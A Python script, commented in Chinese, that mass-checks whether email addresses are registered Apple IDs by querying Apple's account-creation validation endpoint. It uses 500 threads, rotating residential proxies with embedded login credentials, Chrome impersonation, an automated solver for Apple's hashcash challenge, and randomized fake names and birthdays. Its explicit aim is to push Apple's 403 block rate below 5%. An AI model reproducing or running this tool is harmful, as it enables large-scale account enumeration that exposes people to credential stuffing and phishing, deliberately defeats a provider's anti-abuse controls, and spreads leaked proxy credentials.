#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
修复版 - 会话复用4次 + 随机化 + 不循环邮箱
目标: 找出在Apple 4次复用限制下的真实稳态吞吐
"""
import os, sys, time, threading, json, hashlib, uuid, random
sys.path.insert(0, r'C:\Users\Administrator\Desktop\id检查')
try: sys.stdout.reconfigure(encoding='utf-8', errors='replace')
except: pass

from curl_cffi import requests as rq

PROXY_BASE = 'unlimited.iprocket.io:12000:USERpcVTjw-zone-custom:5DZ7S6'
ACCOUNT_URL  = 'https://account.apple.com/account'
VALIDATE_URL = 'https://account.apple.com/account/create/validation/appleid'

def sticky_proxy(tag):
    h,p,u,pw = PROXY_BASE.split(':')
    return f'http://{u}-session-{tag}:{pw}@{h}:{p}'

def solve_hc(bits, chal):
    if not bits or not chal: return ''
    prefix = f'1:{bits}:{chal}:'
    for i in range(10_000_000):
        t = prefix + str(i)
        h = hashlib.sha1(t.encode()).digest()
        n = bits // 8; r = bits % 8
        if all(b==0 for b in h[:n]) and (r==0 or (h[n]>>(8-r))==0):
            return t
    return ''

class Stats:
    def __init__(self):
        self.total = 0; self.reg = 0; self.unreg = 0
        self.f403 = 0; self.f503 = 0
        self.init_count = 0
        self.lock = threading.Lock()

class Session:
    def __init__(self, tag):
        self.tag = tag
        self.proxy = sticky_proxy(tag)
        self.sess = None
        self.sid = ''; self.scnt = ''; self.hc = ''
        self.uses = 0
        self.max_uses = 4  # ← Apple实测限制

    def reset(self, new_tag=False):
        if new_tag:
            self.tag = uuid.uuid4().hex[:8]
            self.proxy = sticky_proxy(self.tag)
        if self.sess:
            try: self.sess.close()
            except: pass
        self.sess = None
        self.sid = self.scnt = self.hc = ''
        self.uses = 0

    def init(self, stats):
        self.reset()
        self.sess = rq.Session(impersonate='chrome')
        try:
            r = self.sess.get(ACCOUNT_URL,
                headers={'Accept':'text/html','Accept-Language':'en-US',
                         'Origin':'https://account.apple.com',
                         'Referer':'https://account.apple.com/account'},
                proxies={'http': self.proxy, 'https': self.proxy},
                timeout=15, stream=True)
            if r.status_code != 200:
                self.reset(new_tag=True)
                return False
            self.sid  = r.headers.get('X-Apple-ID-Session-Id','')
            self.scnt = r.headers.get('scnt','')
            hcb = int(r.headers.get('X-Apple-HC-Bits','0') or '0')
            hcc = r.headers.get('X-Apple-HC-Challenge','')
            try: r.close()
            except: pass
            if not self.sid or not self.scnt:
                self.reset(new_tag=True)
                return False
            self.hc = solve_hc(hcb, hcc)
            self.uses = 0
            with stats.lock:
                stats.init_count += 1
            return True
        except Exception:
            self.reset(new_tag=True)
            return False

    def validate(self, email, stats):
        """随机化参数 + 详细错误统计"""
        # 随机化姓名和生日
        first_names = ['John','James','Robert','Michael','David','William','Richard','Joseph','Thomas','Charles']
        last_names = ['Smith','Johnson','Williams','Brown','Jones','Garcia','Miller','Davis','Rodriguez','Martinez']

        hdrs = {
            'Accept':'application/json','Content-Type':'application/json',
            'Origin':'https://account.apple.com',
            'Referer':'https://account.apple.com/account',
            'Sec-Fetch-Dest':'empty','Sec-Fetch-Mode':'cors',
            'Sec-Fetch-Site':'same-origin','X-Requested-With':'XMLHttpRequest',
            'X-Apple-ID-Session-Id': self.sid, 'scnt': self.scnt,
        }
        if self.hc: hdrs['X-Apple-HC'] = self.hc

        body = json.dumps({'account':{'name':email,'person':{
            'name':{
                'firstName': random.choice(first_names),
                'lastName': random.choice(last_names)
            },
            'birthday': f'{random.randint(1970,2000)}-{random.randint(1,12):02d}-{random.randint(1,28):02d}'
        }}})

        try:
            r = self.sess.post(VALIDATE_URL, data=body, headers=hdrs,
                proxies={'http': self.proxy, 'https': self.proxy}, timeout=12)
            self.uses += 1
            status = r.status_code

            if status == 403:
                with stats.lock: stats.f403 += 1
                return '403'
            if status == 503:
                with stats.lock: stats.f503 += 1
                return '503'
            if status in (200,400,409):
                txt = r.text.lower()
                if 'alreadyused' in txt or 'not available' in txt or 'already' in txt:
                    return 'reg'
                else:
                    return 'unreg'
            return 'err'
        except Exception:
            return 'err'

def worker(email_queue, stats, stop):
    s = Session(uuid.uuid4().hex[:8])

    while not stop.is_set():
        # 取邮箱（不循环，每个邮箱只用一次）
        try:
            em = email_queue.get_nowait()
        except:
            break

        # 确保有可用会话
        while not s.sid or s.uses >= s.max_uses:
            if s.init(stats):
                break
            time.sleep(0.05)

        # validate
        result = s.validate(em, stats)
        with stats.lock:
            stats.total += 1
            if result == 'reg':
                stats.reg += 1
            elif result == 'unreg':
                stats.unreg += 1
            elif result == '403':
                # 403立刻换新会话
                s.reset(new_tag=True)

        # 随机延迟（降低请求模式规律性）
        time.sleep(random.uniform(0.01, 0.03))

def main():
    src = r'C:\Users\Administrator\Desktop\新建文件夹 (4)\AppleID批量检测结果.txt'
    with open(src, encoding='utf-8', errors='ignore') as f:
        emails = [l.strip().split(':')[0] for l in f if '@' in l]

    # 取2000个测试（每个只用一次）
    test_emails = emails[:2000]

    import queue
    q = queue.Queue()
    for e in test_emails: q.put(e)

    print(f'邮箱: {len(test_emails)} 个 (每个只检测一次)')
    print(f'会话复用: 4次/会话 (Apple实测限制)')
    print(f'随机化: 姓名+生日')
    print(f'')

    stats = Stats()
    stop = threading.Event()

    concurrency = 500
    ths = [threading.Thread(target=worker, args=(q, stats, stop), daemon=True)
           for _ in range(concurrency)]

    print(f'启动 {concurrency} 并发...')
    t0 = time.time()
    for t in ths: t.start()

    # 实时进度
    last_total = 0
    while not q.empty():
        time.sleep(5)
        with stats.lock:
            done = stats.total
            reg = stats.reg
            f403 = stats.f403
            f503 = stats.f503
            init_cnt = stats.init_count
        delta = done - last_total
        last_total = done
        el = time.time() - t0
        inst = delta / 5
        avg = done / el

        print(f'  [{int(el):3d}s] 瞬时={inst:5.1f}/s 均速={avg:5.1f}/s | '
              f'完成={done:4d}/{len(test_emails)} REG={reg:4d} 403={f403:4d} init={init_cnt:4d}',
              flush=True)

    for t in ths: t.join(timeout=30)
    stop.set()
    el = time.time() - t0

    print('\n' + '='*75)
    print('修复版测试 - 会话复用4次 + 随机化')
    print('='*75)
    print(f'测试数量:    {len(test_emails)}')
    print(f'总耗时:      {el:.1f}s')
    print(f'')
    print(f'【吞吐性能】')
    print(f'  总检测:      {stats.total}')
    print(f'  平均吞吐:    {stats.total/el:.1f}/s')
    print(f'  init次数:    {stats.init_count} ({stats.total/stats.init_count if stats.init_count else 0:.1f}次/会话)')
    print(f'')
    print(f'【准确性】')
    print(f'  已注册:      {stats.reg} ({100*stats.reg/stats.total if stats.total else 0:.1f}%)')
    print(f'  未注册:      {stats.unreg} ({100*stats.unreg/stats.total if stats.total else 0:.1f}%)')
    print(f'')
    print(f'【风控情况】')
    print(f'  403拦截:     {stats.f403} ({100*stats.f403/stats.total if stats.total else 0:.1f}%)')
    print(f'  503限流:     {stats.f503} ({100*stats.f503/stats.total if stats.total else 0:.1f}%)')
    print('='*75)

    if stats.f403 / stats.total < 0.05 if stats.total else False:
        print(f'\n✅ 403率 < 5%，风控问题已解决')
    else:
        print(f'\n⚠️  403率仍然偏高，需进一步优化')

    print(f'\n单账号真实稳态吞吐: {stats.total/el:.1f}/s')

if __name__ == '__main__':
    main()
